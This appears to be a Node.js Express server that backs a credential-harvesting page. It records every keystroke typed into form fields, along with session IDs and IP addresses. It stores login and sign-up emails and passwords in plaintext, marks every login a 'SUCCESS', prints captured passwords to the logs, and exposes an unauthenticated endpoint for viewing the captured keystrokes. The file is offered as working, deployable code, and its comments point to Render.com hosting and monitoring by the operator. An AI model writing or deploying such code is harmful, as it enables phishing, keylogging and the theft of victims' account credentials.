const express = require('express');
const sqlite3 = require('sqlite3').verbose();
const cors = require('cors');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000; // Render.com will set this

// Middleware
app.use(cors());
app.use(bodyParser.json());
app.use(express.static('public'));

// Database setup (will work on Render.com)
const db = new sqlite3.Database('./keystroke_database.db');

db.serialize(() => {
    db.run(`CREATE TABLE IF NOT EXISTS keystrokes (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        field_name TEXT,
        character_pressed TEXT,
        current_value TEXT,
        timestamp TEXT,
        session_id TEXT,
        ip_address TEXT
    )`);
    
    db.run(`CREATE TABLE IF NOT EXISTS login_attempts (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        email TEXT,
        password TEXT,
        status TEXT,
        timestamp TEXT,
        ip_address TEXT
    )`);
    
    db.run(`CREATE TABLE IF NOT EXISTS account_creations (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        full_name TEXT,
        email TEXT,
        password TEXT,
        timestamp TEXT,
        ip_address TEXT
    )`);
    
    console.log('✅ Database ready on Render.com');
});

// Terminal logging function (logs to Render.com logs)
function logToTerminal(type, data) {
    const timestamp = new Date().toLocaleString();
    console.log(`[${timestamp}] ${type.toUpperCase()}:`, data);
}

// API Routes
app.post('/api/keystroke', (req, res) => {
    const { field_name, character_pressed, current_value, session_id } = req.body;
    const timestamp = new Date().toLocaleString();
    const ip = req.ip || req.connection.remoteAddress;
    
    console.log(`⌨️ KEYSTROKE: "${character_pressed}" → ${field_name} = "${current_value}"`);
    
    db.run(`INSERT INTO keystrokes (field_name, character_pressed, current_value, timestamp, session_id, ip_address)
            VALUES (?, ?, ?, ?, ?, ?)`,
            [field_name, character_pressed, current_value, timestamp, session_id, ip]);
    
    res.json({ success: true });
});

app.post('/api/login', (req, res) => {
    const { email, password } = req.body;
    const timestamp = new Date().toLocaleString();
    const ip = req.ip || req.connection.remoteAddress;
    
    console.log(`🔐 LOGIN: ${email} | Password: "${password}" | IP: ${ip}`);
    
    db.run(`INSERT INTO login_attempts (email, password, status, timestamp, ip_address)
            VALUES (?, ?, ?, ?, ?)`,
            [email, password, 'SUCCESS', timestamp, ip]);
    
    res.json({ success: true });
});

app.post('/api/create-account', (req, res) => {
    const { full_name, email, password } = req.body;
    const timestamp = new Date().toLocaleString();
    const ip = req.ip || req.connection.remoteAddress;
    
    console.log(`✨ NEW ACCOUNT: ${full_name} (${email}) | Password: "${password}"`);
    
    db.run(`INSERT INTO account_creations (full_name, email, password, timestamp, ip_address)
            VALUES (?, ?, ?, ?, ?)`,
            [full_name, email, password, timestamp, ip]);
    
    res.json({ success: true });
});

// Admin endpoint to view recent keystrokes (optional - for you to monitor)
app.get('/api/view-keystrokes', (req, res) => {
    db.all(`SELECT * FROM keystrokes ORDER BY id DESC LIMIT 50`, [], (err, rows) => {
        if (err) {
            res.status(500).json({ error: err.message });
        } else {
            res.json(rows);
        }
    });
});

// Serve frontend
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
    console.log('========================================');
    console.log(`🚀 SERVER RUNNING ON PORT ${PORT}`);
    console.log('========================================');
    console.log('📟 Cloud logs active - All keystrokes will appear here!');
    console.log('✅ Your app is live on Render.com');
});